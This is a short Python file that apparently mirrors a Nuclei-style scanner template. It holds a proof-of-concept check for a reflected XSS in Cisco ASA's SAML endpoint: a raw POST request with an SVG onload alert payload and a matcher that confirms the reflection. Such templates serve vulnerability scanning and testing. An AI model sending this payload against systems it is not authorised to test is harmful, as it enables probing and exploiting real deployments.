# -*- coding: utf-8 -*-
# POC: Cisco ASA XSS with vulnerable parameter SAMLResponse  [severity: medium]
# 源文件: 56 - T21.yml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'Cisco-ASA-XSS',
 'info': {'name': 'Cisco ASA XSS with vulnerable parameter SAMLResponse',
          'author': 'shifacyclewala & hackergautam',
          'severity': 'medium',
          'tags': 'xss,cisco'},
 'requests': [{'raw': ['POST /+CSCOE+/saml/sp/acs?tgname=a HTTP/1.1\n'
                       'Host: {{Hostname}}\n'
                       'Content-Length: 43\n'
                       'Content-Type: application/x-www-form-urlencoded; charset=UTF-8\n'
                       '\n'
                       'SAMLResponse="><svg/onload=alert(\'randomxss\')>\n'],
               'redirects': True,
               'max-redirects': 2,
               'matchers-condition': 'and',
               'matchers': [{'type': 'regex',
                             'regex': ['randomxss'],
                             'part': 'body',
                             'condition': 'and'}]}]}
